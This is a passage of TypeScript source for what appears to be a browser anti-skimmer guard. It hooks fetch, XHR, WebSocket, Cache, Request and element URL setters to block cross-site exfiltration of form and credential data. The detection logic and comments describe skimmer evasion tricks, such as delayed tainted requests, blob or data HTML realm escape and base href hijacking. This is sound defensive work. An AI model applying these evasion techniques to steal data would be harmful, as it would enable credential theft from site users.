          ),
        technicalDetail: `Zero-plaintext block: ${channel.toUpperCase()} cross-site exfiltration to ${parsedTarget.hostname}`,
        actionTaken: 'blocked'
      });
      return false;
    }

    if (result.isTokenLeak && isActive('tokenExfilWarn')) {
      const targetHost = parsedTarget.hostname;
      if (!reportedTokenHosts.has(targetHost) && reportedTokenHosts.size < 20) {
        reportedTokenHosts.add(targetHost);
        emitSignal({
          type: 'TOKEN_EXFIL',
          score: 15,
          severity: 'low',
          title: pick(
            cfg.locale,
            '留意到讀取憑證儲存區後發起跨站連線',
            'Observed cross-site transmission following credential storage access'
          ),
          summary:
            result.reason ||
            pick(
              cfg.locale,
              '偵測到存取 Cookie 或憑證儲存鍵值後立即向非本站伺服器發送連線，已靜默記錄。',
              'Script accessed Cookie or token storage keys immediately before sending a cross-site request. Silently logged.'
            ),
          technicalDetail: `Zero-plaintext notice: credential storage access -> ${targetHost}`,
          actionTaken: 'warned',
          silentUi: true
        });
      }
    }

    return true;
  }

  function extractFetchTargetUrl(input: RequestInfo | URL): string {
    if (typeof input === 'string') return input;
    if (input && typeof (input as Request).url === 'string') return (input as Request).url;
    return String(input ?? '');
  }

  const SAFELISTED_STD_HEADERS = new Set([
    'accept',
    'accept-language',
    'content-language',
    'content-type',
    'cache-control',
    'pragma',
    'if-modified-since',
    'if-none-match',
    'if-range',
    'priority',
    'sec-ch-ua',
    'sec-ch-ua-mobile',
    'sec-ch-ua-platform',
    'sec-fetch-dest',
    'sec-fetch-mode',
    'sec-fetch-site',
    'x-requested-with'
  ]);

  const STRICT_BYTE_RANGE_REGEX = /^bytes=\d+-\d*(?:,\s*\d+-\d*)*$/i;

  function inspectSingleHeader(rawName: string, rawVal: unknown): { customBytes: number; validByteRange: boolean } {
    const lower = String(rawName || '').toLowerCase();
    const valStr = String(rawVal ?? '');
    if (lower === 'range') {
      if (STRICT_BYTE_RANGE_REGEX.test(valStr.trim())) {
        return { customBytes: 0, validByteRange: true };
      }
      return { customBytes: valStr.length, validByteRange: false };
    }
    if (SAFELISTED_STD_HEADERS.has(lower)) {
      return { customBytes: 0, validByteRange: false };
    }
    return { customBytes: valStr.length, validByteRange: false };
  }

  /**
   * 100% Zero-Plaintext Custom Header Byte-Length Estimator:
   * Sums ONLY `.length` of non-safelisted HTTP headers (never stores or copies header values)
   * while validating numeric RFC byte-range headers (`Range: bytes=0-524287`) for MSE media streaming.
   */
  function inspectCustomHeaders(headers: unknown): { customBytes: number; hasValidByteRange: boolean } {
    if (!headers) return { customBytes: 0, hasValidByteRange: false };
    let total = 0;
    let hasValidByteRange = false;
    try {
      if (typeof Headers !== 'undefined' && headers instanceof Headers) {
        headers.forEach((val, key) => {
          const h = inspectSingleHeader(key, val);
          total += h.customBytes;
          if (h.validByteRange) hasValidByteRange = true;
        });
      } else if (Array.isArray(headers)) {
        for (let i = 0; i < headers.length; i++) {
          const pair = headers[i];
          if (Array.isArray(pair) && pair.length >= 2) {
            const h = inspectSingleHeader(String(pair[0]), pair[1]);
            total += h.customBytes;
            if (h.validByteRange) hasValidByteRange = true;
          }
        }
      } else if (typeof headers === 'object') {
        for (const [k, v] of Object.entries(headers as Record<string, unknown>)) {
          const h = inspectSingleHeader(k, v);
          total += h.customBytes;
          if (h.validByteRange) hasValidByteRange = true;
        }
      }
    } catch {
      // Ignore
    }
    return { customBytes: total, hasValidByteRange };
  }

  function estimateCustomHeadersBytes(headers: unknown): number {
    return inspectCustomHeaders(headers).customBytes;
  }

  // Delayed `new Request(url, init)` Taint-Stashing Guard:
  // Catches attackers who pack stolen fields into `new Request(crossSiteUrl, { method: 'POST', body })`
  // inside the 2.5s window and delay `fetch(req)` / `cache.add(req)` until after the window expires!
  const taintedRequests = new WeakSet<Request>();
  if (typeof Request !== 'undefined' && typeof Proxy !== 'undefined') {
    const OrigRequest = window.Request;
    const WrappedRequest = cloakAsNative(
      new Proxy(OrigRequest, {
        construct(target, args, newTarget) {
          const req = Reflect.construct(target, args, newTarget) as Request;
          if (isActive('skimmerGuard') && isDirectSecretStashWindowActive()) {
            try {
              const init = args[1] as RequestInit | undefined;
              const parsed = new SafeURL(req.url, document.baseURI || location.href);
              if (!isSameSite(location.href, parsed.href)) {
                const hdrInfo = inspectCustomHeaders(init?.headers || req.headers);
                let bytes = estimatePayloadBytes(init?.body) + hdrInfo.customBytes;
                const method = (req.method || 'GET').toUpperCase();
                if (bytes === 0 && method !== 'GET' && method !== 'HEAD') {
                  bytes = 16;
                }
                const isRangeMediaGet =
                  bytes === 0 &&
                  method === 'GET' &&
                  hdrInfo.hasValidByteRange &&
                  /\.(?:mp4|m4s|m4v|m4a|webm|ts|m3u8|mpd|aac|mp3|ogg|opus)$/i.test(parsed.pathname);
                const isBenignMediaGet =
                  bytes === 0 && method === 'GET' && isBenignFirstPartyCdnMediaGet(parsed.href);
                const reqDom = getRegistrableDomain(parsed.hostname);
                const isPreEstablishedFirstParty =
                  Boolean(reqDom && preSecretObservedDomains.has(reqDom)) &&
                  lastCrossSiteSecretReadAt === 0 &&
                  lastHiddenAutofillTrapAt === 0 &&
                  findUntrustedCrossSiteCallerDomains(getAuthenticCallStack()).length === 0;
                if (
                  !isRangeMediaGet &&
                  !isBenignMediaGet &&
                  !isPreEstablishedFirstParty &&
                  (bytes >= 6 || parsed.search.length >= 6)
                ) {
                  taintedRequests.add(req);
                }
              }
            } catch {
              // Ignore malformed URL
            }
          }
          return req;
        }
      }),
      'Request'
    );
    try {
      window.Request = WrappedRequest;
    } catch {
      // Ignore
    }
  }

  const origFetch = window.fetch.bind(window);
  window.fetch = cloakAsNative(function (input: RequestInfo | URL, init?: RequestInit): Promise<Response> {
    if (typeof Request !== 'undefined' && input instanceof Request && taintedRequests.has(input) && isActive('skimmerGuard')) {
      let host = 'external';
      try {
        host = new SafeURL(input.url, location.href).hostname;
      } catch {
        // Ignore
      }
      emitSignal({
        type: 'SKIMMER_EXFIL',
        score: 90,
        severity: 'high',
        title: pick(
          cfg.locale,
          '已阻斷預先封裝的延遲 Request 跨站竊取敏感資料',
          'Blocked Delayed Pre-Constructed Request Exfiltration'
        ),
        summary: pick(
          cfg.locale,
          '偵測到腳本於讀取敏感欄位瞬間預先建立跨站 Request 物件並延遲發送，已即時攔截。',
          'Script packed sensitive form access into a cross-site Request object and attempted delayed transmission. Blocked.'
        ),
        technicalDetail: `Blocked delayed tainted Request fetch to ${host}`,
        actionTaken: 'blocked'
      });
      return Promise.reject(new TypeError('Blocked by Basalt Skimmer Guard'));
    }
    const url = extractFetchTargetUrl(input);
    const initHdr = inspectCustomHeaders(init?.headers);
    let bytes = estimatePayloadBytes(init?.body) + initHdr.customBytes;
    let hasValidRange = initHdr.hasValidByteRange;
    let method = (init?.method || 'GET').toUpperCase();
    let keepalive = Boolean(init?.keepalive);
    if (typeof Request !== 'undefined' && input instanceof Request) {
      const reqHdr = inspectCustomHeaders(input.headers);
      bytes += reqHdr.customBytes;
      if (reqHdr.hasValidByteRange) hasValidRange = true;
      method = (init?.method || input.method || 'GET').toUpperCase();
      if (!keepalive && input.keepalive) keepalive = true;
    }
    if (bytes === 0 && method !== 'GET' && method !== 'HEAD') {
      bytes = 16;
    }
    const isExitFetch = keepalive && document.visibilityState === 'hidden';
    if (!checkOutboundRequest(url, bytes, 'http', isExitFetch, method === 'GET' && bytes === 0 && hasValidRange)) {
      return Promise.reject(new TypeError('Blocked by Basalt Skimmer Guard'));
    }
    return init !== undefined ? origFetch(input, init) : origFetch(input);
  }, 'fetch');

  const origXhrOpen = XMLHttpRequest.prototype.open;
  const origXhrSetHeader = XMLHttpRequest.prototype.setRequestHeader;
  const origXhrSend = XMLHttpRequest.prototype.send;
  const xhrUrls = new WeakMap<XMLHttpRequest, string>();
  const xhrMethods = new WeakMap<XMLHttpRequest, string>();
  const xhrHeaderBytes = new WeakMap<XMLHttpRequest, number>();
  const xhrHasValidRange = new WeakMap<XMLHttpRequest, boolean>();

  XMLHttpRequest.prototype.open = cloakAsNative(function (
    this: XMLHttpRequest,
    method: string,
    url: string | URL,
    ...rest: unknown[]
  ): void {
    xhrUrls.set(this, String(url));
    xhrMethods.set(this, String(method || 'GET').toUpperCase());
    xhrHeaderBytes.set(this, 0);
    xhrHasValidRange.set(this, false);
    return (origXhrOpen as (...args: unknown[]) => void).apply(this, [method, url, ...rest]);
  }, 'open') as typeof XMLHttpRequest.prototype.open;

  if (origXhrSetHeader) {
    try {
      XMLHttpRequest.prototype.setRequestHeader = cloakAsNative(function (
        this: XMLHttpRequest,
        name: string,
        value: string
      ): void {
        const h = inspectSingleHeader(name, value);
        if (h.customBytes > 0) {
          xhrHeaderBytes.set(this, (xhrHeaderBytes.get(this) || 0) + h.customBytes);
        }
        if (h.validByteRange) {
          xhrHasValidRange.set(this, true);
        }
        return origXhrSetHeader.call(this, name, value);
      }, 'setRequestHeader');
    } catch {
      // Ignore
    }
  }

  XMLHttpRequest.prototype.send = cloakAsNative(function (
    this: XMLHttpRequest,
    body?: Document | XMLHttpRequestBodyInit | null
  ): void {
    const url = xhrUrls.get(this) || '';
    const method = xhrMethods.get(this) || 'GET';
    let bytes = estimatePayloadBytes(body) + (xhrHeaderBytes.get(this) || 0);
    if (bytes === 0 && method !== 'GET' && method !== 'HEAD') {
      bytes = 16;
    }
    const validRangeGet = method === 'GET' && bytes === 0 && Boolean(xhrHasValidRange.get(this));
    if (url && !checkOutboundRequest(url, bytes, 'http', false, validRangeGet)) {
      try {
        this.abort();
      } catch {
        // Ignore
      }
      return;
    }
    return origXhrSend.call(this, body);
  }, 'send');

  const rawSendBeacon = safeProp<typeof navigator.sendBeacon>(navigator, 'sendBeacon');
  if (typeof rawSendBeacon === 'function') {
    const origSendBeacon = rawSendBeacon.bind(navigator);
    try {
      navigator.sendBeacon = cloakAsNative(function (url: string | URL, data?: BodyInit | null): boolean {
        const bytes = estimatePayloadBytes(data);
        const isExitBeacon = document.visibilityState === 'hidden' || lastPageExitOrHideAt > 0;
        if (!checkOutboundRequest(String(url), bytes, 'http', isExitBeacon)) {
          return false;
        }
        return origSendBeacon(url, data);
      }, 'sendBeacon');
    } catch {
      // Ignore
    }
  }

  if (typeof WebSocket !== 'undefined') {
    const OrigWebSocket = window.WebSocket;
    const wsUrls = new WeakMap<WebSocket, string>();

    const WrappedWebSocket = cloakAsNative(
      new Proxy(OrigWebSocket, {
        construct(target, args, newTarget) {
          const urlStr = String(args[0] ?? '');
          if (!checkLocalhostProbe(urlStr)) {
            throw new DOMException('Blocked by Basalt Local Network Guard', 'SecurityError');
          }
          const ws = Reflect.construct(target, args, newTarget) as WebSocket;
          wsUrls.set(ws, urlStr);
          return ws;
        }
      }),
      'WebSocket'
    );

    const origWsSend = OrigWebSocket.prototype.send;
    OrigWebSocket.prototype.send = cloakAsNative(function (
      this: WebSocket,
      data: string | ArrayBufferLike | Blob | ArrayBufferView
    ): void {
      const targetUrl = wsUrls.get(this) || this.url || '';
      if (targetUrl) {
        const bytes = estimatePayloadBytes(data);
        if (!checkOutboundRequest(targetUrl, bytes, 'ws')) {
          try {
            this.close();
          } catch {
            // Ignore
          }
          return;
        }
      }
      return origWsSend.call(this, data);
    }, 'send');

    try {
      window.WebSocket = WrappedWebSocket;
    } catch {
      // Ignore
    }
  }

  // Covert Subresource, Frame/Object, Hyperlink Auditing (`<a ping>`) & SSE Exfiltration Channels
  function checkPingListAllowed(rawPing: string): boolean {
    if (!rawPing) return true;
    const tokens = rawPing.trim().split(/\s+/);
    for (let i = 0; i < tokens.length; i++) {
      if (tokens[i] && !checkOutboundRequest(tokens[i], 16, 'http')) {
        return false;
      }
    }
    return true;
  }

  function checkSrcsetAllowed(rawSrcset: string): boolean {
    if (!rawSrcset) return true;
    const urls = extractUrlsFromSrcset(rawSrcset);
    for (let i = 0; i < urls.length; i++) {
      if (!checkOutboundRequest(urls[i], 0, 'subresource')) {
        return false;
      }
    }
    return true;
  }

  function checkBaseHrefAllowed(rawHref: string): boolean {
    if (!rawHref || !isActive('runtimeIsolation')) return true;
    const badScheme = detectDangerousProtocol(rawHref);
    if (badScheme) {
      emitSignal({
        type: 'DANGEROUS_PROTOCOL',
        score: 85,
        severity: 'high',
        title: pick(
          cfg.locale,
          `已阻斷動態 Base 標籤呼叫高風險系統協定（${badScheme}:）`,
          `Blocked Dynamic <base> Tag High-Risk OS Protocol (${badScheme}:)`
        ),
        summary: pick(
          cfg.locale,
          '網頁腳本試圖透過 <base href> 植入本機系統協定，已被即時攔截。',
          'Script attempted to inject a dangerous OS protocol via <base href>. Blocked.'
        ),
        technicalDetail: `Blocked <base href> dangerous scheme: ${badScheme}:`,
        actionTaken: 'blocked'
      });
      return false;
    }
    try {
      const absBase = new SafeURL(rawHref, location.href).href;
      if (!isSameSite(location.href, absBase)) {
        emitSignal({
          type: 'SKIMMER_EXFIL',
          score: 85,
          severity: 'high',
          title: pick(
            cfg.locale,
            '已阻斷動態竄改網頁基底路徑（<base href> 跨站劫持）',
            'Blocked Dynamic Cross-Site <base href> Hijacking'
          ),
          summary: pick(
            cfg.locale,
            '網頁腳本試圖動態插入跨站 <base href> 劫持站內相對表單與資源路徑，已被即時攔截。',
            'Script attempted to dynamically inject a cross-site <base href> to hijack relative forms and links. Blocked.'
          ),
          technicalDetail: `Blocked dynamic cross-site <base href> to ${new SafeURL(absBase).hostname}`,
          actionTaken: 'blocked'
        });
        return false;
      }
    } catch {
      // Ignore malformed base URL
    }
    return true;
  }

  // Zero-Plaintext `blob:` HTML/SVG & `data:text/html` Frame/Popup Sandbox-Escape Guard (v1.9.0)
  const taintedHtmlBlobUrls = new Set<string>();
  const ACTIVE_HTML_DATA_URI_REGEX = /^\s*data:\s*(?:text\/html|image\/svg\+xml|application\/xhtml\+xml)/i;

  if (typeof SafeURL.createObjectURL === 'function') {
    const origCreateObjectURL = SafeURL.createObjectURL.bind(SafeURL);
    try {
      URL.createObjectURL = cloakAsNative(function (obj: Blob | MediaSource): string {
        const resUrl = origCreateObjectURL(obj);
        if (
          isActive('skimmerGuard') &&
          isSecretExfilWindowActive() &&
          typeof Blob !== 'undefined' &&
          obj instanceof Blob &&
          /html|svg|xml|javascript/i.test(obj.type || '')
        ) {
          if (taintedHtmlBlobUrls.size >= 32) {
            const first = taintedHtmlBlobUrls.values().next().value;
            if (first) taintedHtmlBlobUrls.delete(first);
          }
          taintedHtmlBlobUrls.add(resUrl);
        }
        return resUrl;
      }, 'createObjectURL');
    } catch {
      // Ignore
    }
  }

  function checkFrameOrPopupRealmUrlAllowed(url: string, contextLabel: string): boolean {
    if (!url || !isActive('skimmerGuard')) return true;
    const isTaintedBlob = url.startsWith('blob:') && taintedHtmlBlobUrls.has(url);
    const isTaintedHtmlData = isSecretExfilWindowActive() && ACTIVE_HTML_DATA_URI_REGEX.test(url);
    if (isTaintedBlob || isTaintedHtmlData) {
      emitSignal({
        type: 'SKIMMER_EXFIL',
        score: 90,
        severity: 'high',
        title: pick(
          cfg.locale,
          '已阻斷透過動態 Blob／Data HTML 框架逃逸竊取敏感資料',
          'Blocked Dynamic Blob/Data HTML Realm Escape Exfiltration'
        ),
        summary: pick(
          cfg.locale,
          '偵測到敏感欄位遭讀取後立即建立動態 HTML Blob／Data 頁面試圖繞過防線，已即時阻斷。',
          'Blocked loading a dynamically synthesized HTML Blob/Data document immediately after sensitive field access.'
        ),
        technicalDetail: `Blocked tainted ${isTaintedBlob ? 'blob:' : 'data:text/html'} realm escape via ${contextLabel}`,
        actionTaken: 'blocked'
      });
      return false;
    }
    return true;
  }

  // Modern Chromium Cookie Store API (`window.cookieStore.get` / `getAll`) Zero-Plaintext Credential Sensor
  const winCookieStore = safeProp<{
    get?: (...args: unknown[]) => Promise<unknown>;
    getAll?: (...args: unknown[]) => Promise<unknown>;
  }>(window, 'cookieStore');
  if (winCookieStore) {
    const csProto = Object.getPrototypeOf(winCookieStore) as Record<string, unknown> | null;
    const csTarget = csProto && typeof csProto.get === 'function' ? csProto : (winCookieStore as Record<string, unknown>);
    for (const csMethod of ['get', 'getAll'] as const) {
      const origCsFn = csTarget[csMethod];
      if (typeof origCsFn === 'function') {
        try {
          csTarget[csMethod] = cloakAsNative(function (this: unknown, ...args: unknown[]): Promise<unknown> {
            if (isActive('tokenExfilWarn')) {
              lastCredentialStorageReadAt = SafeDateNow();
            }
            return (origCsFn as (...a: unknown[]) => Promise<unknown>).apply(this, args);
          }, csMethod);
        } catch {
          // Ignore
        }
      }
    }
  }

  function hasExplicitTinyOrHiddenIframeStyle(htmlEl: HTMLIFrameElement): boolean {
    if (htmlEl.hidden) return true;
    const inlineDisplay = (htmlEl.style?.display || '').trim().toLowerCase();
    const inlineVis = (htmlEl.style?.visibility || '').trim().toLowerCase();
    if (inlineDisplay === 'none' || inlineVis === 'hidden') return true;

    const isExplicitlyTiny = (raw: string, minPx: number): boolean => {
      const t = (raw || '').trim().toLowerCase();
      if (!t || t === 'auto' || t === '100%' || t.endsWith('%') || t.endsWith('vw') || t.endsWith('vh')) return false;
      const n = parseFloat(t);
      return Number.isFinite(n) && n < minPx;
    };

    if (
      isExplicitlyTiny(htmlEl.getAttribute('width') || '', 180) ||
      isExplicitlyTiny(htmlEl.style?.width || '', 180) ||
      isExplicitlyTiny(htmlEl.getAttribute('height') || '', 50) ||
      isExplicitlyTiny(htmlEl.style?.height || '', 50)
    ) {
      return true;
    }
    return false;
  }

  function isInteractiveSizedWidgetIframe(el: Element, allowUnconnectedPendingLayout = false): boolean {
    if (!el || (el.tagName || '').toUpperCase() !== 'IFRAME') return false;
    const htmlEl = el as HTMLIFrameElement;
    if (hasExplicitTinyOrHiddenIframeStyle(htmlEl)) return false;

    const parseDimOk = (attrVal: string, styleVal: string, minPx: number): boolean => {
      const a = (attrVal || '').trim();
      const s = (styleVal || '').trim();
      if (a === '100%' || s === '100%' || s.endsWith('vw') || s.endsWith('vh')) return true;
      const sNum = parseFloat(s);
      if (Number.isFinite(sNum) && sNum >= minPx) return true;
      const aNum = parseFloat(a);
      if (Number.isFinite(aNum) && aNum >= minPx) return true;
      return false;
    };

    let widthOk = parseDimOk(htmlEl.getAttribute('width') || '', htmlEl.style?.width || '', 180);
    let heightOk = parseDimOk(htmlEl.getAttribute('height') || '', htmlEl.style?.height || '', 50);

    if (!htmlEl.isConnected && allowUnconnectedPendingLayout && !widthOk && !heightOk) {
      // Widget SDKs frequently assign `iframe.src` one statement before `iframe.width = '304'` / `appendChild(iframe)`.
      // Deferred microtask verification aborts the frame if synchronous setup subsequently hides or shrinks it.
      return true;
    }

    if ((!widthOk || !heightOk) && htmlEl.isConnected) {
      try {
        const st = window.getComputedStyle(htmlEl);
        if (st.display === 'none' || st.visibility === 'hidden') return false;
        const rect = htmlEl.getBoundingClientRect();
        if (rect.width >= 180) widthOk = true;
        if (rect.height >= 50) heightOk = true;
      } catch {
        // Ignore
      }
    }
    return widthOk && heightOk;
  }

  function isBenignInteractiveWidgetIframeLoad(
    el: Element,
    rawUrl: string,
    allowUnconnectedPendingLayout = false
  ): boolean {
    if (!isInteractiveSizedWidgetIframe(el, allowUnconnectedPendingLayout)) return false;
    const now = SafeDateNow();
    if (lastCrossSiteSecretReadAt > 0 && now - lastCrossSiteSecretReadAt <= 120_000) return false;
    if (lastHiddenAutofillTrapAt > 0 && now - lastHiddenAutofillTrapAt <= 30_000) return false;

    try {
      const parsed = new SafeURL(rawUrl, document.baseURI || location.href);
      if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') return false;
      if (parsed.search.length < 7) return true;
      let paramCount = 0;
      for (const [k] of parsed.searchParams) {
        if (k) paramCount++;
        if (paramCount >= 2) return true;
      }
      return false;
    } catch {
      return false;
    }
  }

  function findConnectedEmbeddedIframeByName(targetName: string): HTMLIFrameElement | null {
    const trimmed = targetName.trim();
    if (!trimmed) return null;
    const lower = trimmed.toLowerCase();
    if (lower === '_blank' || lower === '_self' || lower === '_top' || lower === '_parent') {
      return null;
    }
    try {
      const iframes = document.querySelectorAll?.('iframe[name]');
      if (iframes) {
        for (let i = 0; i < Math.min(iframes.length, 64); i++) {
          const f = iframes[i] as HTMLIFrameElement;
          if (f.isConnected && (f.getAttribute('name') === trimmed || f.name === trimmed)) {
            return f;
          }
        }
      }
      const hosts = document.querySelectorAll?.('*');
      if (hosts) {
        for (let i = 0; i < Math.min(hosts.length, 250); i++) {
          const sr = hosts[i].shadowRoot;
          if (!sr) continue;
          const sFrames = sr.querySelectorAll('iframe[name]');
          for (let j = 0; j < Math.min(sFrames.length, 16); j++) {
            const sf = sFrames[j] as HTMLIFrameElement;
            if (sf.isConnected && (sf.getAttribute('name') === trimmed || sf.name === trimmed)) {
              return sf;
            }
          }
        }
      }
    } catch {
      // Ignore DOM query errors
    }
    return null;
  }

  function hasConnectedEmbeddedIframeByName(targetName: string): boolean {
    return findConnectedEmbeddedIframeByName(targetName) !== null;
  }

  function hookUrlSetter<T extends Element>(
    proto: T | undefined,
    prop: 'src' | 'href' | 'data' | 'ping' | 'poster' | 'srcset' | 'imageSrcset'
  ): void {
    if (!proto) return;
    const desc = Object.getOwnPropertyDescriptor(proto, prop);
    if (!desc || typeof desc.set !== 'function') return;
    const origSet = desc.set;
    try {
      Object.defineProperty(proto, prop, {
        configurable: true,
        enumerable: desc.enumerable,
        get: desc.get,
        set: cloakAsNative(function (this: T, val: string): void {
          const url = String(val ?? '');
          const tag = (this.tagName || '').toUpperCase();
          if ((tag === 'IFRAME' || tag === 'OBJECT' || tag === 'EMBED') && (prop === 'src' || prop === 'data')) {
            if (url && !checkFrameOrPopupRealmUrlAllowed(url, `${tag.toLowerCase()}.${prop}`)) return;
          }
          if (prop === 'ping') {
            if (url && !checkPingListAllowed(url)) return;
          } else if (prop === 'srcset' || prop === 'imageSrcset') {
            if (url && !checkSrcsetAllowed(url)) return;
          } else if (url) {
            const isWidgetIframe =
              tag === 'IFRAME' && prop === 'src' && isBenignInteractiveWidgetIframeLoad(this, url, true);
            if (!isWidgetIframe) {
              if (!checkOutboundRequest(url, 0, 'subresource')) return;
            } else if (!this.isConnected && typeof queueMicrotask === 'function') {
              const frameRef = this as unknown as HTMLIFrameElement;
              queueMicrotask(() => {
                if (hasExplicitTinyOrHiddenIframeStyle(frameRef) || (frameRef.isConnected && !isInteractiveSizedWidgetIframe(frameRef, false))) {
                  if (!checkOutboundRequest(url, 0, 'subresource')) {
                    try {
                      origSet.call(this, 'about:blank');
                    } catch {
                      // Ignore
                    }
                  }
                }
              });
            }
          }
          origSet.call(this, val);
        }, `set ${prop}`)
      });
    } catch {
      // Ignore
    }
  }

  if (typeof HTMLImageElement !== 'undefined') {
    hookUrlSetter(HTMLImageElement.prototype, 'src');
    hookUrlSetter(HTMLImageElement.prototype, 'srcset');
  }
  if (typeof HTMLScriptElement !== 'undefined') hookUrlSetter(HTMLScriptElement.prototype, 'src');
  if (typeof HTMLLinkElement !== 'undefined') {
    hookUrlSetter(HTMLLinkElement.prototype, 'href');
    hookUrlSetter(HTMLLinkElement.prototype, 'imageSrcset');
  }
  if (typeof HTMLMediaElement !== 'undefined') hookUrlSetter(HTMLMediaElement.prototype, 'src');
  if (typeof HTMLVideoElement !== 'undefined') hookUrlSetter(HTMLVideoElement.prototype, 'poster');
  if (typeof HTMLSourceElement !== 'undefined') {
    hookUrlSetter(HTMLSourceElement.prototype, 'src');
    hookUrlSetter(HTMLSourceElement.prototype, 'srcset');
  }
  if (typeof HTMLIFrameElement !== 'undefined') {
    hookUrlSetter(HTMLIFrameElement.prototype, 'src');
    const srcdocDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'srcdoc');
    if (srcdocDesc && typeof srcdocDesc.set === 'function') {
      const origSrcdocSet = srcdocDesc.set;
      try {
        Object.defineProperty(HTMLIFrameElement.prototype, 'srcdoc', {
          configurable: true,
          enumerable: srcdocDesc.enumerable,
          get: srcdocDesc.get,
          set: cloakAsNative(function (this: HTMLIFrameElement, val: string): void {
            const str = String(val ?? '');
            if (str && !isIframeSrcdocAllowed(str)) return;
            origSrcdocSet.call(this, val);
          }, 'set srcdoc')
        });
      } catch {
        // Ignore
      }
    }
  }
  if (typeof HTMLEmbedElement !== 'undefined') hookUrlSetter(HTMLEmbedElement.prototype, 'src');
  if (typeof HTMLObjectElement !== 'undefined') hookUrlSetter(HTMLObjectElement.prototype, 'data');
  if (typeof HTMLInputElement !== 'undefined') hookUrlSetter(HTMLInputElement.prototype, 'src');
  if (typeof HTMLTrackElement !== 'undefined') hookUrlSetter(HTMLTrackElement.prototype, 'src');
  if (typeof HTMLAnchorElement !== 'undefined') hookUrlSetter(HTMLAnchorElement.prototype, 'ping');
  if (typeof HTMLAreaElement !== 'undefined') hookUrlSetter(HTMLAreaElement.prototype, 'ping');

  // Close Web Audio (`AudioWorklet`) & CSS Houdini (`PaintWorklet` / `LayoutWorklet`) `Worklet.prototype.addModule(url)` bypass
  if (typeof Worklet !== 'undefined' && typeof Worklet.prototype.addModule === 'function') {
    const origAddModule = Worklet.prototype.addModule;
    try {
      Worklet.prototype.addModule = cloakAsNative(function (
        this: Worklet,
        moduleURL: string | URL,
        options?: WorkletOptions
      ): Promise<void> {
        const urlStr = String(moduleURL ?? '');
        if (urlStr && !checkOutboundRequest(urlStr, 0, 'subresource')) {
          return Promise.reject(new DOMException('Blocked by Basalt Outbound Guard', 'SecurityError'));
        }
        return options !== undefined ? origAddModule.call(this, moduleURL, options) : origAddModule.call(this, moduleURL);
      }, 'addModule');
    } catch {
      // Ignore
    }
  }

  // Close `new Audio(url)` C++ Blink constructor bypass (which bypasses JS `HTMLMediaElement.prototype.src` setter!)
  if (typeof window.Audio === 'function') {
    const OrigAudio = window.Audio;
    const WrappedAudio = cloakAsNative(
      new Proxy(OrigAudio, {
        construct(target, args, newTarget) {
          const rawUrl = args[0] !== undefined ? String(args[0] ?? '') : '';
          if (rawUrl && !checkOutboundRequest(rawUrl, 0, 'subresource')) {
            return Reflect.construct(target, [], newTarget);
          }
          return Reflect.construct(target, args, newTarget);
        }
      }),
      'Audio'
    );
    try {
      window.Audio = WrappedAudio;
    } catch {
      // Ignore
    }
  }

  // Close `Cache.prototype.add` & `Cache.prototype.addAll` C++ Blink Fetch bypass (bypasses JS `window.fetch`!)
  if (typeof Cache !== 'undefined') {
    const checkCacheReqAllowed = (req: RequestInfo | URL): boolean => {
      if (typeof Request !== 'undefined' && req instanceof Request && taintedRequests.has(req) && isActive('skimmerGuard')) {
        emitSignal({
          type: 'SKIMMER_EXFIL',
          score: 90,
          severity: 'high',
          title: pick(
            cfg.locale,
            '已阻斷預先封裝的延遲 Request 透過 Cache API 外傳',
            'Blocked Delayed Tainted Request via Cache API'
          ),
          summary: pick(
            cfg.locale,
            '偵測到敏感欄位讀取後預先建立的跨站 Request 試圖透過 Cache.add 延遲發送，已攔截。',
            'Blocked delayed tainted Request passed to Cache.add/addAll.'
          ),
          technicalDetail: 'Blocked delayed tainted Request in Cache.add/addAll',
          actionTaken: 'blocked'
        });
        return false;
      }
      const url = extractFetchTargetUrl(req);
      let bytes = 0;
      if (typeof Request !== 'undefined' && req instanceof Request) {
        bytes = estimateCustomHeadersBytes(req.headers);
        const m = (req.method || 'GET').toUpperCase();
        if (bytes === 0 && m !== 'GET' && m !== 'HEAD') bytes = 16;
      }
      return checkOutboundRequest(url, bytes, 'http');
    };

    const origCacheAdd = Cache.prototype.add;
    if (typeof origCacheAdd === 'function') {
      try {
        Cache.prototype.add = cloakAsNative(function (this: Cache, request: RequestInfo | URL): Promise<void> {
          if (!checkCacheReqAllowed(request)) {
            return Promise.reject(new TypeError('Blocked by Basalt Outbound Guard'));
          }
          return origCacheAdd.call(this, request);
        }, 'add');
      } catch {
        // Ignore
      }
    }

    const origCacheAddAll = Cache.prototype.addAll;
    if (typeof origCacheAddAll === 'function') {
      try {
        Cache.prototype.addAll = cloakAsNative(function (
          this: Cache,
          requests: Iterable<RequestInfo>
        ): Promise<void> {
          const list = Array.from(requests || []);
          for (let i = 0; i < list.length; i++) {
            if (!checkCacheReqAllowed(list[i])) {
              return Promise.reject(new TypeError('Blocked by Basalt Outbound Guard'));
            }
          }
          return origCacheAddAll.call(this, list);
        }, 'addAll');
      } catch {
        // Ignore
      }
    }
  }

  if (typeof HTMLBaseElement !== 'undefined') {
    const baseHrefDesc = Object.getOwnPropertyDescriptor(HTMLBaseElement.prototype, 'href');
    if (baseHrefDesc && typeof baseHrefDesc.set === 'function') {
      const origBaseHrefSet = baseHrefDesc.set;
      try {
        Object.defineProperty(HTMLBaseElement.prototype, 'href', {
          configurable: true,
          enumerable: baseHrefDesc.enumerable,
          get: baseHrefDesc.get,
          set: cloakAsNative(function (this: HTMLBaseElement, val: string): void {
            if (val && !checkBaseHrefAllowed(String(val))) return;
            origBaseHrefSet.call(this, val);
          }, 'set href')
        });
      } catch {
        // Ignore
      }
    }
  }

  if (typeof SVGAnimatedString !== 'undefined') {
    const baseValDesc = Object.getOwnPropertyDescriptor(SVGAnimatedString.prototype, 'baseVal');
    if (baseValDesc && typeof baseValDesc.set === 'function') {
      const origBaseValSet = baseValDesc.set;
      try {
        Object.defineProperty(SVGAnimatedString.prototype, 'baseVal', {
          configurable: true,
          enumerable: baseValDesc.enumerable,
          get: baseValDesc.get,
          set: cloakAsNative(function (this: SVGAnimatedString, val: string): void {
            const url = String(val ?? '');
            if (url && !checkOutboundRequest(url, 0, 'subresource')) return;
            origBaseValSet.call(this, val);
          }, 'set baseVal')
        });
      } catch {
        // Ignore
      }
    }
  }

  const SUBRESOURCE_TAGS = new Set([
    'IMG',
    'IMAGE',
    'FEIMAGE',
    'USE',
    'SCRIPT',
    'LINK',
    'AUDIO',
    'VIDEO',
    'SOURCE',
    'IFRAME',
    'EMBED',
    'OBJECT',
